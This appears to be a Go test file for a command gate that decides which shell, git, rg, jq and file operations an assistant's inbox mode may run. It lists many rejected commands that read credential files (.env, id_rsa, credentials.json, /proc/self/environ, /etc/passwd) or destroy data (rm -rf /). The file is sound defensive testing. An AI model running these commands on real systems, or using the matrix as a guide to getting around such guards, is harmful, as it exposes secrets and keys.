		{"magic glob", "git diff ':(glob)*.env'", clean},
		{"magic glob --", "git diff -- ':(glob)**.env'", clean},
		{"magic top", "git diff -- ':(top).env'", clean},
		{"magic icase", "git diff -- ':(icase).env'", clean},
		{"magic slash", "git diff -- ':/.env'", clean},
		{"magic exclude !", "git diff -- ':!README.md'", clean},
		{"magic exclude ^", "git diff -- ':^README.md'", clean},
		{"wildcard star", "git diff -- '*.env'", clean},
		{"wildcard qmark", "git diff -- '.en?'", clean},
		{"wildcard bracket", "git diff -- '[.]env'", clean},
		{"status magic", "git status ':(glob)*'", clean},
		{"log magic", "git log -p ':(glob)*.env'", clean},
		{"diff ../.env", "git diff ../.env", clean},
		{"diff sub/../.env", "git diff sub/../.env", clean},
		{"diff .env..HEAD", "git diff .env..HEAD", clean},
		{"diff HEAD..id_rsa", "git diff HEAD..id_rsa", clean},
		{"diff HEAD...id_rsa", "git diff HEAD...id_rsa", clean},
		{"diff HEAD....env", "git diff HEAD....env", clean},
		{"log ^.env", "git log ^.env HEAD", clean},
		{"log ^id_rsa", "git log ^id_rsa HEAD", clean},
		{"show range .env", "git show HEAD:.env..main", clean},
		{"show main..HEAD:.env", "git show main..HEAD:.env", clean},
		{"log -L space .env", "git log -L 1,10:.env", clean},
		{"log -L inline .env", "git log -L1,10:.env", clean},
		{"log -L func id_rsa", "git log -L :main:id_rsa", clean},
		{"diff -M .env", "git diff -M .env", clean},
		{"diff -C .env", "git diff -C .env", clean},
		{"diff -U .env", "git diff -U .env", clean},
		{"diff abbrev .env", "git diff --abbrev .env", clean},
		{"diff unified .env", "git diff --unified .env", clean},
		{"diff color-moved .env", "git diff --color-moved .env", clean},
		{"diff relative .env", "git diff --relative=.env", clean},
		{"log -n .env", "git log -n .env", clean},
		{"blame abbrev .env", "git blame --abbrev .env", clean},
		{"blame score .env", "git blame --score-debug .env", clean},
		{"blame id_rsa", "git blame id_rsa", clean},
		{"blame ed25519", "git blame id_ed25519", clean},
		{"blame .env", "git blame .env", clean},
		{"blame sub .env", "git blame sub/.env", clean},
		{"blame HEAD id_rsa", "git blame HEAD id_rsa", clean},
		{"blame HEAD -- id_rsa", "git blame HEAD -- id_rsa", clean},
		{"blame contents .env", "git blame --contents .env README.md", clean},
		{"annotate id_rsa", "git annotate id_rsa", clean},
		{"annotate .env", "git annotate .env", clean},
		{"cat-file p HEAD:.env", "git cat-file -p HEAD:.env", clean},
		{"cat-file p :0:.env", "git cat-file -p :0:.env", clean},
		{"cat-file p :.env", "git cat-file -p :.env", clean},
		{"cat-file p HEAD:./.env", "git cat-file -p HEAD:./.env", clean},
		{"cat-file p HEAD:id_rsa", "git cat-file -p HEAD:id_rsa", clean},
		{"cat-file p HEAD:sub/id_rsa", "git cat-file -p HEAD:sub/id_rsa", clean},
		{"cat-file p tree", "git cat-file -p 'rev^{tree}:.env'", clean},
		{"cat-file blob", "git cat-file blob HEAD:.env", clean},
		{"cat-file batch", "git cat-file --batch", clean},
		{"cat-file batch-check", "git cat-file --batch-check", clean},
		{"cat-file batch-all", "git cat-file --batch-all-objects", clean},
		{"cat-file batch-cmd", "git cat-file --batch-command", clean},
		{"cat-file textconv", "git cat-file --textconv HEAD:README.md", clean},
		{"cat-file filters", "git cat-file --filters HEAD:README.md", clean},
		{"cat-file follow", "git cat-file --follow-symlinks -p HEAD:README.md", clean},
		{"grep rev .env pathspec", "git grep foo HEAD:.env -- server/internal/node", clean},
		{"grep -e HEAD:.env", "git grep -e foo HEAD:.env", clean},
		{"grep :0:.env", "git grep foo :0:.env", clean},
		{"grep -- .env", "git grep foo -- .env", clean},
		{"grep -- id_rsa", "git grep foo -- id_rsa", clean},
		{"grep magic slash", "git grep foo -- ':/.env'", clean},
		{"grep magic glob", "git grep foo -- ':(glob)*.env'", clean},
		{"ls-tree HEAD:.env", "git ls-tree HEAD:.env", clean},
		{"ls-tree HEAD .env", "git ls-tree HEAD .env", clean},
		{"ls-tree HEAD id_rsa", "git ls-tree HEAD id_rsa", clean},
		{"ls-tree HEAD:.env --", "git ls-tree HEAD:.env -- README.md", clean},
		{"ls-files .env", "git ls-files .env", clean},
		{"ls-files id_rsa", "git ls-files id_rsa", clean},
		{"ls-files pathspec-file", "git ls-files --pathspec-from-file=.env", clean},
		{"rev-parse HEAD:.env", "git rev-parse HEAD:.env", clean},
		{"rev-parse :0:.env", "git rev-parse :0:.env", clean},
		{"rev-list HEAD .env", "git rev-list HEAD .env", clean},
		{"rev-list HEAD -- id_rsa", "git rev-list HEAD -- id_rsa", clean},
	}
	runInboxMatrix(t, f, allowed, rejected)
}

func TestInboxMatrixContentTreeCredentialScan(t *testing.T) {
	f := newInboxFakeHost(t)
	cleanDir := filepath.ToSlash(f.path("clean_proj"))
	cleanSub := filepath.Join(cleanDir, "pkg")
	cleanDir2 := filepath.ToSlash(f.path("clean_proj_2"))
	for _, d := range []string{cleanSub, cleanDir2} {
		if err := os.MkdirAll(d, 0o700); err != nil {
			t.Fatal(err)
		}
	}
	for p, d := range map[string]string{
		filepath.Join(cleanDir, "README.md"):      "hello clean\n",
		filepath.Join(cleanSub, "main.go"):        "package pkg\n",
		filepath.Join(cleanDir2, "README.md"):     "hello clean 2\n",
		filepath.Join(cleanDir, "filter.jq"):      "env\n",
		filepath.Join(cleanDir, "sample.json"):    `{"name":"ok"}`,
		filepath.Join(cleanDir, "plain_bin.data"): "printable\n",
	} {
		if err := os.WriteFile(p, []byte(d), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	if err := os.Symlink(filepath.Join(cleanDir, "README.md"), filepath.Join(cleanDir, "README.link")); err != nil {
		t.Fatal(err)
	}
	mkDirty := func(name string, files map[string]string) string {
		dir := f.path(name)
		for rel, data := range files {
			full := filepath.Join(dir, rel)
			if err := os.MkdirAll(filepath.Dir(full), 0o700); err != nil {
				t.Fatal(err)
			}
			if err := os.WriteFile(full, []byte(data), 0o600); err != nil {
				t.Fatal(err)
			}
		}
		return filepath.ToSlash(dir)
	}
	dirtyEnv := mkDirty("dirty_env", map[string]string{"src/app.go": "package src\n", "sub/.env": "TOKEN=secret\n"})
	dirtyCred := mkDirty("dirty_cred", map[string]string{"src/app.go": "package src\n", "nested/credentials.json": `{"s":1}`})
	dirtyAuth := mkDirty("dirty_auth", map[string]string{"sub/auth.json": `{"t":1}`})
	dirtyKey := mkDirty("dirty_key", map[string]string{"certs/server.key": "PRIVATE KEY\n"})
	dirtyLark := mkDirty("dirty_lark", map[string]string{".lark-cli/config.json": `{"t":1}`})
	dirtyLinkSecret := mkDirty("dirty_symlink_secret", map[string]string{"readme.txt": "hi\n"})
	if err := os.Symlink(f.path(".ssh", "id_rsa"), filepath.Join(dirtyLinkSecret, "leak.txt")); err != nil {
		t.Fatal(err)
	}
	dirtyLinkDir := mkDirty("dirty_symlink_dir", map[string]string{"readme.txt": "hi\n"})
	if err := os.Symlink(cleanDir2, filepath.Join(dirtyLinkDir, "sublink")); err != nil {
		t.Fatal(err)
	}

	allowed := []inboxMatrixCase{
		{"rg hidden clean", "rg --hidden '' " + cleanDir, cleanDir},
		{"rg implicit clean", "rg ''", cleanDir},
		{"grep -r clean", "grep -r '' " + cleanDir, cleanDir},
		{"grep -r implicit", "grep -r ''", cleanDir},
		{"diff -r clean", "diff -r " + cleanDir + " " + cleanDir2, cleanDir},
		{"git grep untracked", "git grep --untracked --no-exclude-standard ''", cleanDir},
		{"git -C clean grep", "git -C " + cleanDir + " grep --untracked --no-exclude-standard ''", f.repo},
		{"strings plain", "strings " + filepath.Join(cleanDir, "plain_bin.data"), cleanDir},
		{"jq clean", "jq -r '.name' " + filepath.Join(cleanDir, "sample.json"), cleanDir},
	}
	rejected := []inboxMatrixCase{
		{"rg .env tree", "rg --hidden '' " + dirtyEnv, cleanDir},
		{"rg credentials tree", "rg '' " + dirtyCred, cleanDir},
		{"rg auth tree", "rg '' " + dirtyAuth, cleanDir},
		{"rg key tree", "rg '' " + dirtyKey, cleanDir},
		{"rg lark tree", "rg '' " + dirtyLark, cleanDir},
		{"rg implicit env", "rg ''", dirtyEnv},
		{"rg symlink ssh", "rg '' " + dirtyLinkSecret, cleanDir},
		{"rg symlink dir", "rg '' " + dirtyLinkDir, cleanDir},
		{"grep -r env", "grep -r '' " + dirtyEnv, cleanDir},
		{"grep -r cred", "grep -r '' " + dirtyCred, cleanDir},
		{"grep -r implicit env", "grep -r ''", dirtyEnv},
		{"diff -r env", "diff -r " + cleanDir + " " + dirtyEnv, cleanDir},
		{"diff -r cred", "diff -r " + dirtyCred + " " + cleanDir, cleanDir},
		{"diff nonrecursive env", "diff " + cleanDir + " " + dirtyEnv, cleanDir},
		{"diff -r symlink", "diff -r " + dirtyLinkSecret + " " + cleanDir, cleanDir},
		{"git grep env", "git grep --untracked --no-exclude-standard ''", dirtyEnv},
		{"git -C cred grep", "git -C " + dirtyCred + " grep --untracked --no-exclude-standard ''", cleanDir},
		{"rg --follow", "rg --follow '' " + cleanDir, cleanDir},
		{"rg -L", "rg -L '' " + cleanDir, cleanDir},
		{"grep -R", "grep -R '' " + cleanDir, cleanDir},
		{"grep dereference", "grep --dereference-recursive '' " + cleanDir, cleanDir},
		{"find -L", "find -L " + cleanDir + " -name '*.go'", cleanDir},
		{"find -follow", "find " + cleanDir + " -follow -name '*.go'", cleanDir},
		{"tree -l", "tree -l " + cleanDir, cleanDir},
		{"fd -L", "fd -L main " + cleanDir, cleanDir},
		{"fd --follow", "fd --follow main " + cleanDir, cleanDir},
		{"ls -RL", "ls -RL " + cleanDir, cleanDir},
		{"du -L", "du -L " + cleanDir, cleanDir},
		{"jq -f", "jq -f " + filepath.Join(cleanDir, "filter.jq") + " " + filepath.Join(cleanDir, "sample.json"), cleanDir},
		{"jq -L", "jq -L " + cleanDir + " '.' " + filepath.Join(cleanDir, "sample.json"), cleanDir},
		{"jq import", `jq 'import "evil" as e; .' ` + filepath.Join(cleanDir, "sample.json"), cleanDir},
		{"strings @list", "strings @paths.list", cleanDir},
		{"cat @list", "cat @" + filepath.Join(cleanDir, "paths.list"), cleanDir},
	}
	// The paths.list fixture references the ssh key but we did not create paths.list;
	// the @-response-file operand is rejected structurally before reading anyway.
	runInboxMatrix(t, f, allowed, rejected)

	if os.Geteuid() != 0 {
		locked := filepath.Join(f.path("unreadable_root"), "locked")
		if err := os.MkdirAll(locked, 0o700); err != nil {
			t.Fatal(err)
		}
		if err := os.Chmod(locked, 0o000); err != nil {
			t.Fatal(err)
		}
		t.Cleanup(func() { _ = os.Chmod(locked, 0o700) })
		if CheckInboxBash(f.host(), "rg '' "+filepath.Join(f.path("unreadable_root")), cleanDir, cleanDir, nil, cleanVerdict()) {
			t.Fatal("unreadable subtree must fail closed")
		}
	}
}

func TestInboxPathAllowedPort(t *testing.T) {
	f := newInboxFakeHost(t)
	h := f.host()
	if !CheckInboxPathAllowed(h, "a.txt", f.repo, false) {
		t.Fatal("repo file should be path-allowed")
	}
	if CheckInboxPathAllowed(h, ".env", f.repo, false) {
		t.Fatal(".env must be denied")
	}
	if CheckInboxPathAllowed(h, "~/.ssh/id_rsa", f.repo, false) {
		t.Fatal("ssh key must be denied")
	}
	if CheckInboxPathAllowed(h, "~/.zshrc", f.repo, false) {
		t.Fatal("zshrc must be denied")
	}
	if CheckInboxPathAllowed(h, "/proc/self/environ", f.repo, false) {
		t.Fatal("/proc must be denied")
	}
	// Relative baseCwd fails closed.
	if CheckInboxPathAllowed(h, "../.ssh", ".", true) {
		t.Fatal("relative baseCwd must fail closed")
	}
	// @response-file and file: URIs fail closed.
	if CheckInboxPathAllowed(h, "@paths.list", f.repo, false) {
		t.Fatal("@response-file must be denied")
	}
	if CheckInboxPathAllowed(h, "file:///etc/passwd", f.repo, false) {
		t.Fatal("file URI must be denied")
	}
	// Symlink + .. escape is resolved against the filesystem before lexical collapse.
	symRoot := t.TempDir()
	// Link to the assistant state dir; link/.. therefore lands on the Persona dir
	// that holds secret.key, matching the node fixture's link_to_persona layout.
	if err := os.Symlink(filepath.Join(f.dir, "assistant"), filepath.Join(symRoot, "link")); err != nil {
		t.Skip("symlinks:", err)
	}
	escape := filepath.Join(symRoot, "link", "..", "secret.key")
	if CheckInboxPathAllowed(h, escape, f.repo, false) {
		t.Fatal("symlink + .. escape to secret.key must be denied")
	}
}

func TestInboxLocalCommandPort(t *testing.T) {
	f := newInboxFakeHost(t)
	h := f.host()
	if !CheckInboxLocalCommand(h, "git", []string{"status"}, f.repo, false) {
		t.Fatal("git status should be allowed via local command port")
	}
	if CheckInboxLocalCommand(h, "rm", []string{"-rf", "/"}, f.repo, false) {
		t.Fatal("rm must be denied")
	}
	if CheckInboxLocalCommand(h, "python3", []string{"-c", "print(1)"}, f.repo, false) {
		t.Fatal("python3 -c must be denied")
	}
	if !CheckInboxLocalCommand(h, "cat", []string{"a.txt"}, f.repo, false) {
		t.Fatal("cat repo file should be allowed")
	}
	if CheckInboxLocalCommand(h, "cat", []string{".env"}, f.repo, false) {
		t.Fatal("cat .env must be denied")
	}
}

func TestInboxGateVerdictMatching(t *testing.T) {
	f := newInboxFakeHost(t)
	h := f.host()
	gates := []proto.CommandGate{{Command: "ex", PathPrefix: ""}}
	// A clean verdict with one read-only gate call permits the GET.
	v := NewInboxGateVerdict(true, true, []InboxGateCall{NewInboxGateCall(false, 0, nil)})
	if !CheckInboxBash(h, "ex GET /conversations | rg hello", f.repo, f.repo, gates, v) {
		t.Fatal("pre-judged read-only gate GET should be allowed")
	}
	// A verdict that is not clean fails at Layer 0 even with matching calls.
	bad := v
	bad.clean = false
	if CheckInboxBash(h, "ex GET /conversations", f.repo, f.repo, gates, bad) {
		t.Fatal("non-clean verdict must fail closed")
	}
	// No matching call denies the gate command.
	empty := cleanVerdict()
	if CheckInboxBash(h, "ex GET /conversations", f.repo, f.repo, gates, empty) {
		t.Fatal("gate call without a verdict entry must be denied")
	}
	// A CLI call must match args exactly.
	cliGates := []proto.CommandGate{}
	cliV := NewInboxGateVerdict(true, true, []InboxGateCall{NewInboxGateCall(true, 0, []string{"im", "+chat-messages-list", "--chat-id", "oc_1"})})
	if !CheckInboxBash(h, "lark-cli im +chat-messages-list --chat-id oc_1 | rg hello", f.repo, f.repo, cliGates, cliV) {
		t.Fatal("matching read-only lark-cli call should be allowed")
	}
	// An output flag on the CLI call is refused regardless of the verdict.
	if CheckInboxBash(h, "lark-cli im +chat-messages-list --chat-id oc_1 -o /tmp/x", f.repo, f.repo, cliGates, cliV) {
		t.Fatal("lark-cli -o output must be denied")
	}
}

// TestInboxKeyGuardMutation proves the key guard is actually wired: flipping the
// Layer-0 verdict or the secret callback changes the decision.
func TestInboxKeyGuardMutation(t *testing.T) {
	f := newInboxFakeHost(t)
	h := f.host()
	cmd := "cat ~/.ssh/id_rsa"
	if CheckInboxBash(h, cmd, f.repo, f.repo, nil, cleanVerdict()) {
		t.Fatal("baseline: ssh key read must be denied")
	}
	// Disable only the secret callback: ReadGuarded still covers ~/.ssh, so the
	// decision must stay denied; this asserts defense in depth rather than a
	// single switch.
	h2 := h
	h2.secretPathDenied = func(string, string, bool) bool { return false }
	if CheckInboxBash(h2, cmd, f.repo, f.repo, nil, cleanVerdict()) {
		t.Fatal("ReadGuarded must still deny the ssh key without SecretPathDenied")
	}
	// Flip the Layer-0 verdict: even a safe command is rejected.
	if CheckInboxBash(h, "git status", f.repo, f.repo, nil, InboxGateVerdict{}) {
		t.Fatal("zero verdict must deny git status")
	}
}
